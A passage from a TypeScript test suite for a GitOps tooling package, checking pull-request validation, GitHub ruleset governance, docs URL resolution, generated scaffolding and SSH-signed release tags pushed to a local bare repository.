  assert.equal(exactMatch.ok, true, exactMatch.errors.join('; '))

  const collisionSuffixMatch = validatePullRequest({
    prTitle: 'feat: init feat',
    prBody: 'issues:\n- feat: init feat (#12)',
    baseRef: 'dev',
    headRef: 'feat/init-feat-12',
    linkedIssues: [{ number: 12, title: 'feat: init feat', state: 'open', isPullRequest: false }],
  })
  assert.equal(collisionSuffixMatch.ok, true, collisionSuffixMatch.errors.join('; '))

  const systemSyncMatch = validatePullRequest({
    prTitle: 'chore: sync main (v0.1.0) into dev',
    prBody: 'issues:\n- chore: sync main (v0.1.0) into dev (#99)',
    baseRef: 'dev',
    headRef: 'chore/sync-main-v0-1-0',
    isSameRepo: true,
    linkedIssues: [
      { number: 99, title: 'chore: sync main (v0.1.0) into dev', state: 'open', isPullRequest: false },
    ],
  })
  assert.equal(systemSyncMatch.ok, true, systemSyncMatch.errors.join('; '))

  const forkSyncBypass = validatePullRequest({
    prTitle: 'chore: update docs',
    prBody: 'issues:\n- chore: update docs (#100)',
    baseRef: 'dev',
    headRef: 'chore/sync-unrelated',
    isSameRepo: false,
    linkedIssues: [
      { number: 100, title: 'chore: update docs', state: 'open', isPullRequest: false },
    ],
  })
  assert.equal(forkSyncBypass.ok, false)
  assert.match(forkSyncBypass.errors.join('\n'), /must match Issue\/Pull Request title .* 1:1/)

  const mismatchedDevPr = validatePullRequest({
    prTitle: 'perf: eliminate blocking GitHub fetch waterfall on dashboard load',
    prBody: 'issues:\n- perf: eliminate blocking GitHub fetch waterfall on dashboard load (#26)',
    baseRef: 'dev',
    headRef: 'perf/fast-github-dashboard-load',
    linkedIssues: [
      {
        number: 26,
        title: 'perf: eliminate blocking GitHub fetch waterfall on dashboard load',
        state: 'open',
        isPullRequest: false,
      },
    ],
  })
  assert.equal(mismatchedDevPr.ok, false)
  assert.match(mismatchedDevPr.errors.join('\n'), /must match Issue\/Pull Request title .* 1:1/)

  const mismatchedReleasePr = validatePullRequest({
    prTitle: 'fix: patch checkout timeout',
    prBody: 'issues:\n- fix: patch checkout timeout (#40)',
    baseRef: 'release/v0.1.0',
    headRef: 'fix/other-slug',
    linkedIssues: [
      { number: 40, title: 'fix: patch checkout timeout', state: 'open', isPullRequest: false },
    ],
  })
  assert.equal(mismatchedReleasePr.ok, false)
  assert.match(mismatchedReleasePr.errors.join('\n'), /expected branch 'fix\/patch-checkout-timeout'/)

  assert.equal(EGGY_STAGE_ENVIRONMENTS.local.appSlug, 'eggysh-local')
  assert.equal(EGGY_STAGE_ENVIRONMENTS.dev.apiUrl, 'https://api-dev.eggy.sh')
  assert.equal(EGGY_STAGE_ENVIRONMENTS.stg.apiUrl, 'https://api-stg.eggy.sh')
  assert.equal(EGGY_STAGE_ENVIRONMENTS.hot.apiUrl, 'https://api-hot.eggy.sh')
  assert.equal(EGGY_STAGE_ENVIRONMENTS.prod.apiUrl, 'https://api.eggy.sh')
  assert.equal(resolveEggyAppSlugForUrl('http://localhost:3000'), 'eggysh-local')
  assert.equal(resolveEggyAppSlugForUrl('http://localhost:3001'), 'eggysh-local')
  assert.equal(resolveEggyAppSlugForUrl('https://api-dev.eggy.sh'), 'eggysh-dev')
  assert.equal(resolveEggyAppSlugForUrl('https://dev.eggy.sh'), 'eggysh-dev')
  assert.equal(resolveEggyAppSlugForUrl('https://api-stg.eggy.sh'), 'eggysh-stg')
  assert.equal(resolveEggyAppSlugForUrl('https://stg.eggy.sh'), 'eggysh-stg')
  assert.equal(resolveEggyAppSlugForUrl('https://api-hot.eggy.sh'), 'eggysh-hot')
  assert.equal(resolveEggyAppSlugForUrl('https://hot.eggy.sh'), 'eggysh-hot')
  assert.equal(resolveEggyAppSlugForUrl('https://api.eggy.sh'), 'eggysh')
  assert.equal(resolveEggyAppSlugForUrl('https://eggy.sh'), 'eggysh')
})

test('applyRepositoryGovernance degrades gracefully on Free-plan 403 with rollback and warnings, filters multi-app bypass_actors, and protects pool update rule', async () => {
  // 1. Dependabot pool ruleset includes `update` restriction when Eggy App bypass actors exist
  const poolWithBypass = buildRulesetPayloads({
    mode: 'personal',
    mainBranch: 'main',
    devBranch: 'dev',
    dependabotPoolBranch: 'chore/dependabot',
    eggyAppIds: [6149935, 6300614]
  }).find((r) => r.name === 'Eggy dependabot Pool Protection')
  assert.ok(poolWithBypass)
  assert.equal(
    poolWithBypass.rules.some((r) => r.type === 'update'),
    true
  )

  const poolWithoutBypass = buildRulesetPayloads({
    mode: 'personal',
    mainBranch: 'main',
    devBranch: 'dev',
    dependabotPoolBranch: 'chore/dependabot'
  }).find((r) => r.name === 'Eggy dependabot Pool Protection')
  assert.ok(poolWithoutBypass)
  assert.equal(
    poolWithoutBypass.rules.some((r) => r.type === 'update'),
    false
  )

  // 2. Multi-app 422 filtering preserves ALL installed Eggy App IDs when 1 candidate is uninstalled
  const installedIds = new Set([6149935, 6300614])
  const finalActorsByPath = new Map<string, number[]>()
  const multiGh = {
    repository: 'eggysh/demo',
    async rest<T = unknown>(
      path: string,
      opts?: { method?: string; body?: unknown }
    ): Promise<{ ok: boolean; status: number; data: T }> {
      if (path === '/repos/eggysh/demo') {
        return { ok: true, status: 200, data: { default_branch: 'main', private: false } as T }
      }
      if (path === '/repos/eggysh/demo/git/ref/heads/dev') {
        return { ok: true, status: 200, data: { object: { sha: 'abc1234' } } as T }
      }
      if (path.startsWith('/repos/eggysh/demo/rulesets?')) {
        return {
          ok: true,
          status: 200,
          data: [
            { id: 1, name: 'Eggy main Protection' },
            { id: 2, name: 'Eggy dev Protection' },
            { id: 3, name: 'Eggy release Protection' },
            { id: 4, name: 'Eggy SemVer Tag Protection' },
            { id: 5, name: 'Eggy Floating Tag Protection' },
            { id: 6, name: 'Eggy dependabot Pool Protection' }
          ] as T
        }
      }
      if (opts?.method === 'PUT' && path.startsWith('/repos/eggysh/demo/rulesets/')) {
        const body = opts.body as { bypass_actors?: Array<{ actor_id: number }> }
        const actors = Array.isArray(body?.bypass_actors) ? body.bypass_actors : []
        if (actors.some((a) => !installedIds.has(a.actor_id))) {
          return { ok: false, status: 422, data: { message: 'Integration not installed' } as T }
        }
        finalActorsByPath.set(
          path,
          actors.map((a) => a.actor_id)
        )
        return { ok: true, status: 200, data: {} as T }
      }
      return { ok: true, status: 200, data: {} as T }
    }
  }
  const multiRes = await applyRepositoryGovernance(multiGh, {
    mode: 'personal',
    mainBranch: 'main',
    devBranch: 'dev',
    dependabotPoolBranch: 'chore/dependabot',
    eggyAppIds: [6149935, 9999999, 6300614]
  })
  assert.equal(multiRes.rulesetsApplied, true)
  assert.deepEqual(finalActorsByPath.get('/repos/eggysh/demo/rulesets/2'), [6149935, 6300614])
  assert.deepEqual(finalActorsByPath.get('/repos/eggysh/demo/rulesets/3'), [6149935, 6300614])
  assert.deepEqual(finalActorsByPath.get('/repos/eggysh/demo/rulesets/6'), [6149935, 6300614])

  // 3. Free-plan private repo HTTP 403 triggers safety rollback (`delete_branch_on_merge: false`) AND degrades gracefully with prominent upgrade warning
  for (const [mode, expectedPlan] of [
    ['personal', /GitHub Pro/],
    ['organization', /GitHub Team\/Enterprise/]
  ] as const) {
    const patchBodies: unknown[] = []
    const blockedGh = {
      repository: 'eggysh/private-demo',
      async rest<T = unknown>(
        path: string,
        opts?: { method?: string; body?: unknown }
      ): Promise<{ ok: boolean; status: number; data: T }> {
        if (path === '/repos/eggysh/private-demo' && opts?.method === 'PATCH') {
          patchBodies.push(opts.body)
          return { ok: true, status: 200, data: {} as T }
        }
        if (path === '/repos/eggysh/private-demo') {
          return { ok: true, status: 200, data: { default_branch: 'main', private: true } as T }
        }
        if (path === '/repos/eggysh/private-demo/git/ref/heads/dev') {
          return { ok: true, status: 200, data: { object: { sha: 'abc1234' } } as T }
        }
        if (path.startsWith('/repos/eggysh/private-demo/rulesets')) {
          return {
            ok: false,
            status: 403,
            data: { message: 'Upgrade to GitHub Pro or make this repository public to enable this feature.' } as T
          }
        }
        return { ok: true, status: 200, data: {} as T }
      }
    }
    const res = await applyRepositoryGovernance(blockedGh, {
      mode,
      mainBranch: 'main',
      devBranch: 'dev'
    })
    assert.equal(res.devBranchReady, true)
    assert.equal(res.settingsHardened, true)
    assert.equal(res.rulesetsApplied, false)
    assert.equal(res.rulesetsSkippedDueToPlan, true)
    assert.ok(typeof res.protectionWarning === 'string')
    assert.match(res.protectionWarning, /UNPROTECTED PRIVATE REPOSITORY WARNING/)
    assert.match(res.protectionWarning, expectedPlan)
    assert.ok(res.warnings.some((w) => w.includes('UNPROTECTED PRIVATE REPOSITORY WARNING')))
    assert.deepEqual(patchBodies[patchBodies.length - 1], { delete_branch_on_merge: false })
  }

  assert.equal(
    isGitHubRulesetPlanRestrictionError(403, 'Upgrade to GitHub Pro or make this repository public to enable this feature.'),
    true
  )
  assert.equal(isGitHubRulesetPlanRestrictionError(403, 'Must have admin rights to Repository.'), false)
  assert.equal(
    isGitHubDraftPrPlanRestrictionError(422, 'Draft pull requests are not supported in private repositories on your current plan.'),
    true
  )
  assert.equal(isGitHubDraftPrPlanRestrictionError(403, 'Resource not accessible by integration'), false)

  assert.match(
    formatUnprotectedRepositoryWarning({
      repository: 'eggysh/public-demo',
      mode: 'personal',
      mainBranch: 'main',
      devBranch: 'dev',
      isPrivate: false
    }),
    /100% free \(\$0\) on public repositories/
  )
  assert.ok(
    new UnsupportedPrivateRepoRulesetsError({
      repository: 'eggysh/platform',
      mode: 'organization',
      mainBranch: 'main',
      devBranch: 'dev'
    }).code === 'UNSUPPORTED_PRIVATE_REPO_RULESETS'
  )

  assert.match(
    formatUnsupportedPrivateRepoRulesetsMessage({
      repository: 'eggysh/platform',
      mode: 'organization',
      mainBranch: 'main',
      devBranch: 'dev'
    }),
    /GitHub Team\/Enterprise/
  )

  // 4. Transient non-422 failure during actor probing must NOT cache a partial bypass actor set
  const seenProbeActors: number[][] = []
  let failActorAOnce = true
  const flakyGh = {
    repository: 'eggysh/flaky-probe',
    async rest<T = unknown>(
      path: string,
      opts?: { method?: string; body?: unknown }
    ): Promise<{ ok: boolean; status: number; data: T }> {
      if (path === '/repos/eggysh/flaky-probe') {
        return { ok: true, status: 200, data: { default_branch: 'main', private: false } as T }
      }
      if (path === '/repos/eggysh/flaky-probe/git/ref/heads/dev') {
        return { ok: true, status: 200, data: { object: { sha: 'abc1234' } } as T }
      }
      if (path.startsWith('/repos/eggysh/flaky-probe/rulesets?')) {
        return {
          ok: true,
          status: 200,
          data: [
            { id: 1, name: 'Eggy main Protection' },
            { id: 2, name: 'Eggy dev Protection' },
            { id: 3, name: 'Eggy release Protection' },
            { id: 4, name: 'Eggy SemVer Tag Protection' },
            { id: 5, name: 'Eggy Floating Tag Protection' },
          ] as T
        }
      }
      if (opts?.method === 'PUT' && path.startsWith('/repos/eggysh/flaky-probe/rulesets/')) {
        const body = opts.body as { bypass_actors?: Array<{ actor_id: number }> }
        const ids = (Array.isArray(body?.bypass_actors) ? body.bypass_actors : []).map((a) => a.actor_id)
        seenProbeActors.push(ids)
        if (ids.includes(9999999)) {
          return { ok: false, status: 422, data: { message: 'Not installed' } as T }
        }
        if (ids.length === 1 && ids[0] === 6149935 && failActorAOnce) {
          failActorAOnce = false
          return { ok: false, status: 503, data: { message: 'Temporary outage' } as T }
        }
        return { ok: true, status: 200, data: {} as T }
      }
      return { ok: true, status: 200, data: {} as T }
    }
  }
  const flakyRes = await applyRepositoryGovernance(flakyGh, {
    mode: 'personal',
    mainBranch: 'main',
    devBranch: 'dev',
    eggyAppIds: [6149935, 9999999, 6300614]
  })
  // Subsequent ruleset (`Eggy release Protection`, id 3) must still include 6149935 & 6300614!
  assert.equal(
    seenProbeActors.some((ids) => ids.length === 2 && ids.includes(6149935) && ids.includes(6300614)),
    true
  )
  assert.ok(flakyRes.warnings.some((w) => /HTTP 503/.test(w)))

  // 5. Dotted production host preview keeps single-level normalized stage defaults (`docs-api-stg.eggy.sh`)
  const dottedPreview = PresetsModule.resolveCustomDomainSubdomainsPreview({
    rootDomain: 'docs.api.eggy.sh',
  })
  assert.equal(dottedPreview?.prodHost, 'docs.api.eggy.sh')
  assert.equal(dottedPreview?.stgHost, 'docs-api-stg.eggy.sh')
  assert.equal(dottedPreview?.hotfixHost, 'docs-api-hot.eggy.sh')
  assert.equal(dottedPreview?.devHost, 'docs-api-dev.eggy.sh')

  // 6. Explicit `publishPackage: false` omits the GitHub Packages `package:` job in standalone `release.yml`
  for (const wfMode of ['split-actions', 'unified-action'] as const) {
    const disabledPkgArtifacts = generateAllConfigurationArtifacts({
      ...createDefaultUserConfiguration('general'),
      owner: 'eggysh',
      repoName: 'no-pkg-repo',
      workflowMode: wfMode,
      publishPackage: false,
      publishGithubPackages: true,
    })
    const releaseYml =
      disabledPkgArtifacts.find((f) => f.path === '.github/workflows/release.yml')?.content ?? ''
    assert.equal(/\n {2}package:\n/.test(releaseYml), false, `${wfMode} must omit package job when publishPackage is false`)
  }
})

test('@eggysh/core cloud-signed direct tag refs, clean OIDC npmjs workflow, & Git-driven SemVer resolution', async () => {
  // 1. Direct GitHub Cloud `web-flow`-verified tag refs (zero unsigned POST /git/tags calls)
  const commitSha = 'a'.repeat(40)
  const seenCalls: Array<{ method: string; url: string; body?: unknown }> = []
  const origFetch = globalThis.fetch
  globalThis.fetch = (async (input: string | URL | Request, init?: RequestInit) => {
    const url = String(input)
    const method = (init?.method || 'GET').toUpperCase()
    const body = init?.body ? JSON.parse(String(init.body)) : undefined
    seenCalls.push({ method, url, body })
    if (method === 'POST' && url.endsWith('/git/tags')) {
      assert.fail('POST /git/tags must never be called because GitHub leaves bot annotated tags unsigned')
    }
    if (method === 'GET' && url.endsWith(`/commits/${commitSha}`)) {
      return new Response(
        JSON.stringify({ commit: { verification: { verified: true, reason: 'valid' } } }),
        { status: 200 }
      )
    }
    if (method === 'GET' && url.includes('/git/ref/tags/')) {
      return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 })
    }
    if (method === 'POST' && url.endsWith('/git/refs')) {
      return new Response(
        JSON.stringify({ ref: (body as { ref?: string })?.ref, object: { sha: commitSha, type: 'commit' } }),
        { status: 201 }
      )
    }
    return new Response(JSON.stringify({}), { status: 200 })
  }) as typeof fetch
  try {
    const gh = createGitopsGitHubClient({
      token: 'ghs_test_token_1234567890abcdef',
      repository: 'eggysh/demo',
      apiUrl: 'https://api.github.com'
    })
    const relTag = await gh.createSignedReleaseTag('v0.1.1', commitSha)
    assert.equal(relTag.tagSha, commitSha)
    assert.equal(relTag.verified, true)
    const floatRes = await gh.syncFloatingTag('v0', commitSha, 'v0.1.1')
    assert.equal(floatRes, 'created')
  } finally {
    globalThis.fetch = origFetch
  }
  const postedRefs = seenCalls.filter((c) => c.method === 'POST' && c.url.endsWith('/git/refs'))
  assert.deepEqual(
    postedRefs.map((c) => c.body),
    [
      { ref: 'refs/tags/v0.1.1', sha: commitSha },
      { ref: 'refs/tags/v0', sha: commitSha }
    ]
  )

  // 2. Clean OIDC Trusted Publishing in `publish-npmjs` (no registry-url on setup-node)
  const npmLibArtifacts = generateAllConfigurationArtifacts({
    ...createDefaultUserConfiguration('npm-library'),
    owner: 'eggysh',
    repoName: 'demo-lib',
    workflowMode: 'unified-action',
    publishPackage: true,
    npmRegistry: 'npmjs',
  })
  const npmReleaseYml =
    npmLibArtifacts.find((f) => f.path === '.github/workflows/release.yml')?.content ?? ''
  assert.ok(npmReleaseYml.includes('publish-npmjs:'))
  assert.ok(!npmReleaseYml.includes('registry-url: "https://registry.npmjs.org"'))
  assert.ok(npmReleaseYml.includes(PUBLISHED_ACTION_REFS.eggyshGitops))
  assert.ok(npmReleaseYml.includes('min>=15'))
  assert.ok(npmReleaseYml.includes('OIDC permission denied for this action'))
  assert.ok(npmReleaseYml.includes('npm stage publish "$TARBALL" --access public'))

  // 3. Zero-env Git/Vercel SemVer resolution ignores baseline '0.0.1' placeholder
  assert.equal(
    BlueprintsModule.resolveSemverFromGitEnvironment({
      APP_VERSION: 'v0.0.1',
      VERCEL_GIT_COMMIT_MESSAGE: 'release: v1.2.0 (#42)\n\nNotes'
    }),
    '1.2.0'
  )
  assert.equal(
    BlueprintsModule.resolveSemverFromGitEnvironment({
      APP_VERSION: '0.0.1',
      VERCEL_GIT_COMMIT_REF: 'release/v0.3.0'
    }),
    '0.3.0'
  )
})

test('EGGY_DOCS_DOMAINS, stage-aware docs URL resolvers, and 3-pane Docs UI design system rule', () => {
  assert.deepEqual(EGGY_DOCS_DOMAINS, {
    production: 'docs.eggy.sh',
    staging: 'docs-stg.eggy.sh',
    hotfix: 'docs-hot.eggy.sh',
    development: 'docs-dev.eggy.sh',
  })
  assert.equal(resolveEggyDocsStage('PROD'), 'PROD')
  assert.equal(resolveEggyDocsStage('https://eggy.sh'), 'PROD')
  assert.equal(resolveEggyDocsStage('https://api-stg.eggy.sh'), 'STG')
  assert.equal(resolveEggyDocsStage('release/v0.2.0'), 'STG')
  assert.equal(resolveEggyDocsStage('hotfix/v0.1.2'), 'HOT')
  assert.equal(resolveEggyDocsStage('https://docs-hot.eggy.sh/guides/gitflow'), 'HOT')
  assert.equal(resolveEggyDocsStage('dev.eggy.sh'), 'DEV')
  assert.equal(resolveEggyDocsStage('http://localhost:3000'), 'LOCAL')

  assert.equal(EGGY_LOCAL_DOCS_ORIGIN, 'http://localhost:3002')
  assert.equal(resolveEggyDocsOrigin('PROD'), 'https://docs.eggy.sh')
  assert.equal(resolveEggyDocsOrigin('https://api-stg.eggy.sh'), 'https://docs-stg.eggy.sh')
  assert.equal(resolveEggyDocsOrigin('hotfix/v0.1.2'), 'https://docs-hot.eggy.sh')
  assert.equal(resolveEggyDocsOrigin('dev.eggy.sh'), 'https://docs-dev.eggy.sh')
  assert.equal(resolveEggyDocsOrigin('localhost'), 'http://localhost:3002')
  assert.equal(resolveEggyDocsOrigin('localhost', 'http://localhost:3001'), 'http://localhost:3001')

  assert.equal(buildEggyDocsUrl('/', 'PROD'), 'https://docs.eggy.sh')
  assert.equal(buildEggyDocsUrl('/cli/deps#promote', 'STG'), 'https://docs-stg.eggy.sh/cli/deps#promote')
  assert.equal(buildEggyDocsUrl('guides/gitflow', 'DEV'), 'https://docs-dev.eggy.sh/guides/gitflow')

  const designMd = buildDesignSystemMarkdown(createDefaultShadcnConfiguration())
  assert.match(designMd, /3-Pane Documentation Surface Architecture/)
  assert.match(designMd, /Left Nav \(Main Documentation Navigation\)/)
  assert.match(designMd, /Right Nav \(Sub-Navigation & Smooth Scroll Up \/ Down\)/)
  assert.match(designMd, /Zero Environment \/ Stage Indicators in Any Header/)
  assert.match(designMd, /Zero Double Naming in Dashboard Header Left/)
  assert.match(designMd, /Mandatory Collapsible Right Activity Sidebar/)
  assert.match(designMd, /Universal Standardized `SiteLegalFooter`/)
  assert.equal(designMd.includes('non-production stage `<Badge />`'), false)
  assert.equal(designMd.includes('environment switcher `<DropdownMenu />`'), false)

  const blueprintFiles = generateAllConfigurationArtifacts({
    ...createDefaultUserConfiguration('fullstack'),
    shadcn: createDefaultShadcnConfiguration(),
  })
  const uiBlocks = blueprintFiles.find((f) => f.path === 'eggy/scaffolding/fullstack-ui-blocks.tsx')?.content ?? ''
  const fullstackMd = blueprintFiles.find((f) => f.path === 'eggy/FULLSTACK_APP_BLUEPRINT.md')?.content ?? ''
  const agentsMd = blueprintFiles.find((f) => f.path === 'AGENTS.md')?.content ?? ''
  assert.match(uiBlocks, /export function DashboardPageHeader\(/)
  assert.match(uiBlocks, /export function RightActivitySidebarBoundary\(/)
  assert.match(uiBlocks, /export function MobileRightActivityTrigger\(/)
  assert.match(uiBlocks, /export function FeedbackActionLink\(/)
  assert.match(uiBlocks, /export function SiteLegalFooter\(/)
  assert.match(uiBlocks, /mb-\(--eggy-cookie-clearance,0px\)/)
  assert.match(uiBlocks, /Backoffice \(\{backofficeRole\}\)/)
  assert.match(uiBlocks, />\s*Docs\s*<\/a>/)
  assert.match(uiBlocks, />\s*Support\s*<\/a>/)
  assert.match(uiBlocks, />\s*Status\s*<\/a>/)
  assert.equal(uiBlocks.includes('>Studio<'), false)
  assert.equal(uiBlocks.includes('support.eggy.sh'), false)
  assert.equal(uiBlocks.includes('Eggy team'), false)
  assert.match(uiBlocks, /defaultOpen=\{false\}/)

  const backofficeFiles = new Map(
    BlueprintsModule.buildRunnableBackofficeAppFiles({
      repoName: 'acme-app',
      brandName: 'Acme App',
      description: 'Acme App backoffice',
      shadcn: createDefaultShadcnConfiguration(),
      prodOrigin: 'https://acme.example.com',
      backofficeOrigin: 'https://backoffice.acme.example.com',
    })
  )
  const boFooter = backofficeFiles.get('apps/backoffice/components/site-legal-footer.tsx') ?? ''
  const boFeedbackDialog = backofficeFiles.get('apps/backoffice/components/feedback-action-dialog.tsx') ?? ''
  const boFeedbackApi = backofficeFiles.get('apps/backoffice/app/api/feedback/route.ts') ?? ''
  assert.doesNotMatch(boFooter, />\s*Docs\s*<\/a>/)
  assert.doesNotMatch(boFooter, />\s*Support\s*<\/a>/)
  assert.doesNotMatch(boFooter, />\s*Status\s*<\/a>/)
  assert.match(boFooter, /Terms of Service/)
  assert.match(boFooter, /Privacy Policy/)
  assert.match(boFooter, /<FeedbackActionLink/)
  assert.match(boFooter, />\s*Cookie\s*<\/a>/)
  assert.equal(boFooter.includes('>Studio<'), false)
  assert.match(boFeedbackDialog, /export function FeedbackActionLink\(/)
  assert.match(boFeedbackApi, /export async function POST\(/)
  assert.match(uiBlocks, /side="right"/)
  assert.match(uiBlocks, /freshRecoveryCodes/)
  assert.match(uiBlocks, /hasSavedRecoveryCodes/)
  assert.match(uiBlocks, /Download \.txt/)
  assert.match(uiBlocks, /disabled=\{!hasSavedRecoveryCodes \|\| anyPasskeyBusy\}/)
  assert.match(uiBlocks, /I&apos;ve Saved My Backup Codes/)
  assert.match(fullstackMd, /Zero Env Badges in Headers/)
  assert.match(fullstackMd, /Zero Double Naming in Dashboard Header Left/)
  assert.match(fullstackMd, /Mandatory Collapsed-by-Default Right Activity Sidebar/)
  assert.match(agentsMd, /top-left Brand click navigating to `\/`/)
})

test('@eggysh/core pure Node 24 Ed25519 SSHSIG cloud tag signer & Smart-HTTP push', async () => {
  const { privateKey } = generateKeyPairSync('ed25519')
  const pkcs8Pem = privateKey.export({ format: 'pem', type: 'pkcs8' }).toString()
  const pkcs8B64 = Buffer.from(pkcs8Pem, 'utf8').toString('base64')

  const parsedPem = parseEd25519SigningPrivateKey(pkcs8Pem, 'eggyshbot')
  const parsedB64 = parseEd25519SigningPrivateKey(pkcs8B64, 'eggyshbot')
  assert.equal(parsedPem.opensshPublicKey, parsedB64.opensshPublicKey)
  assert.equal(deriveOpensshEd25519PublicKey(pkcs8Pem, 'eggyshbot'), parsedPem.opensshPublicKey)

  const signer = resolveCloudTagSignerConfig({
    EGGY_TAG_SIGNING_PRIVATE_KEY: pkcs8B64,
    EGGY_TAG_SIGNER_NAME: 'Eggy Bot',
    EGGY_TAG_SIGNER_EMAIL: 'tagger@eggy.example',
  })
  assert.ok(signer)
  assert.equal(signer.signerName, 'Eggy Bot')
  assert.equal(signer.signerEmail, 'tagger@eggy.example')
  assert.equal(resolveCloudTagSignerConfig({}), null)

  const defaultDist = PresetsModule.createDefaultDistributionConfig()
  assert.equal(defaultDist.githubMarketplace.actionBrandingIcon, 'send')
  assert.equal(defaultDist.githubMarketplace.actionBrandingColor, 'red')
  const defaultActionYaml = DistributionModule.buildGitHubActionYaml({
    repoName: 'demo',
    owner: 'eggysh',
  })
  assert.match(defaultActionYaml, /^branding:\s*\r?\n\s+icon: "send"\r?\n\s+color: "red"/m)

  // Verify real Git stateless-rpc receive-pack + `git verify-tag` + OpenSSH key parser end-to-end
  const scratch = mkdtempSync(join(tmpdir(), 'eggy-cloud-signer-'))
  try {
    const bareDir = join(scratch, 'bare.git')
    const workDir = join(scratch, 'work')
    const sshKeyPath = join(scratch, 'id_ed25519')
    mkdirSync(workDir)
    execFileSync('ssh-keygen', ['-q', '-t', 'ed25519', '-N', '', '-C', 'eggyshbot', '-f', sshKeyPath])
    const opensshPriv = readFileSync(sshKeyPath, 'utf8')
    const opensshPubExpected = readFileSync(`${sshKeyPath}.pub`, 'utf8').trim()
    const parsedOpenSsh = parseEd25519SigningPrivateKey(opensshPriv, 'eggyshbot')
    assert.equal(parsedOpenSsh.opensshPublicKey, opensshPubExpected)

    const allowedSigners = join(scratch, 'allowed_signers')
    writeFileSync(allowedSigners, `${signer.signerEmail} ${signer.opensshPublicKey}\n`)

    execFileSync('git', ['init', '--bare', '-q', bareDir])
    execFileSync('git', ['init', '-q', workDir])
    execFileSync('git', ['config', 'user.name', 'Test'], { cwd: workDir })
    execFileSync('git', ['config', 'user.email', 'test@example.com'], { cwd: workDir })
    execFileSync('git', ['commit', '--allow-empty', '-q', '-m', 'init'], { cwd: workDir })
    execFileSync('git', ['remote', 'add', 'origin', bareDir], { cwd: workDir })
    execFileSync('git', ['push', '-q', 'origin', 'HEAD:refs/heads/main'], { cwd: workDir })
    const headSha = execFileSync('git', ['rev-parse', 'HEAD'], { cwd: workDir, encoding: 'utf8' }).trim()

    const built = buildSshSignedAnnotatedTagObject({
      commitSha: headSha,
      tagName: 'v0.1.3',
      message: 'Release v0.1.3',
      signer,
      timestampSec: 1797900000,
    })
    assert.match(built.tagObjectSha, /^[0-9a-f]{40}$/)
    assert.ok(built.armoredSignature.includes('-----BEGIN SSH SIGNATURE-----'))

    const cmd = `${'0'.repeat(40)} ${built.tagObjectSha} refs/tags/v0.1.3\0 report-status agent=eggy/1.0\n`
    const pktLen = (cmd.length + 4).toString(16).padStart(4, '0')
    const reqBuf = Buffer.concat([Buffer.from(`${pktLen}${cmd}0000`, 'ascii'), built.packBuffer])
    const rpOut = execFileSync('git', ['receive-pack', '--stateless-rpc', bareDir], { input: reqBuf }).toString('utf8')
    assert.ok(rpOut.includes('unpack ok'))
    assert.ok(rpOut.includes('ok refs/tags/v0.1.3'))

    execFileSync('git', ['config', 'gpg.format', 'ssh'], { cwd: bareDir })
    execFileSync('git', ['config', 'gpg.ssh.allowedSignersFile', allowedSigners], { cwd: bareDir })
    const tagType = execFileSync('git', ['cat-file', '-t', 'refs/tags/v0.1.3'], { cwd: bareDir, encoding: 'utf8' }).trim()
    assert.equal(tagType, 'tag')
    const verifiedOut = execFileSync('git', ['verify-tag', '-v', 'v0.1.3'], { cwd: bareDir, encoding: 'utf8' })
    assert.ok(verifiedOut.includes('Release v0.1.3'))
  } finally {
    rmSync(scratch, { recursive: true, force: true })
  }

  // Verify createGitopsGitHubClient with tagSigner pushes signed annotated tags over Smart-HTTP
  const commitSha = 'b'.repeat(40)
  const smartHttpCalls: Array<{ method: string; url: string }> = []
  const origFetch = globalThis.fetch
  globalThis.fetch = (async (input: string | URL | Request, init?: RequestInit) => {
    const url = String(input)
    const method = (init?.method || 'GET').toUpperCase()
    smartHttpCalls.push({ method, url })
    if (url.includes('/git/ref/tags/')) {
      return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 })
    }
    if (url.includes('/info/refs?service=git-receive-pack')) {
      return new Response('001f# service=git-receive-pack\n0000', { status: 200 })
    }
    if (url.endsWith('/git-receive-pack')) {
      const bodyBuf = Buffer.from(init?.body as Uint8Array)
      const textHead = bodyBuf.subarray(0, 180).toString('utf8')
      const refMatch = /refs\/tags\/([^\0\s]+)/.exec(textHead)
      const targetRef = refMatch ? `refs/tags/${refMatch[1]}` : 'refs/tags/v0.1.3'
      const okLine = `ok ${targetRef}\n`
      const okPkt = `${(okLine.length + 4).toString(16).padStart(4, '0')}${okLine}`
      return new Response(`000eunpack ok\n${okPkt}0000`, { status: 200 })
    }
    if (url.includes('/git/tags/')) {
      return new Response(JSON.stringify({ verification: { verified: true, reason: 'valid' } }), { status: 200 })
    }
    return new Response(JSON.stringify({}), { status: 200 })
  }) as typeof fetch
  try {
    const gh = createGitopsGitHubClient({
      token: 'ghs_test_token_1234567890abcdef',
      repository: 'eggysh/demo',
      apiUrl: 'https://api.github.com',
      serverUrl: 'https://github.com',
      tagSigner: signer,
    })
    const created = await gh.createSignedReleaseTag('v0.1.3', commitSha, 'Release v0.1.3')
    assert.match(created.tagSha, /^[0-9a-f]{40}$/)
    assert.notEqual(created.tagSha, commitSha)
    assert.equal(created.verified, true)
    const floatStatus = await gh.syncFloatingTag('v0', commitSha, 'v0.1.3')
    assert.equal(floatStatus, 'created')
  } finally {
    globalThis.fetch = origFetch
  }
  assert.equal(
    smartHttpCalls.filter((c) => c.method === 'POST' && c.url.endsWith('/git-receive-pack')).length,
    2
  )
})

test('@eggysh/core GITFLOW_STRICT and AI_AUTOPILOT enforce Zero-Garbage-Branch & Worktree Hygiene', () => {
  const defaultStrict = BlueprintsModule.buildEggyGitflowStrictMarkdown({
    repoName: 'demo',
    mainBranch: 'main',
    devBranch: 'dev',
    hotfixBranch: 'hotfix',
  })
  assert.match(defaultStrict, /Zero-Garbage-Branch & Worktree Hygiene/)
  assert.match(defaultStrict, /Zero-Orphan-Stash Invariant/)
  assert.match(defaultStrict, /eggy stash/)
  assert.match(defaultStrict, /--ignore-stashes/)
  assert.match(defaultStrict, /Default Release Freeze & Pre-Flight `main -> dev` Sync Gate/)
  assert.match(defaultStrict, /eggy release --resume/)
  assert.match(defaultStrict, /\[NOT RECOMMENDED\]/)
  assert.match(defaultStrict, /only `main` and `dev`/)
  assert.match(defaultStrict, /eggy sync --clean/)
  assert.match(defaultStrict, /git worktree prune/)
  for (const action of ['stash-list', 'stash-clean', 'stash-apply', 'stash-drop'] as const) {
    assert.ok(
      EnumsModule.DESKTOP_DAEMON_ACTIONS.includes(action),
      `DESKTOP_DAEMON_ACTIONS must include ${action}`
    )
  }

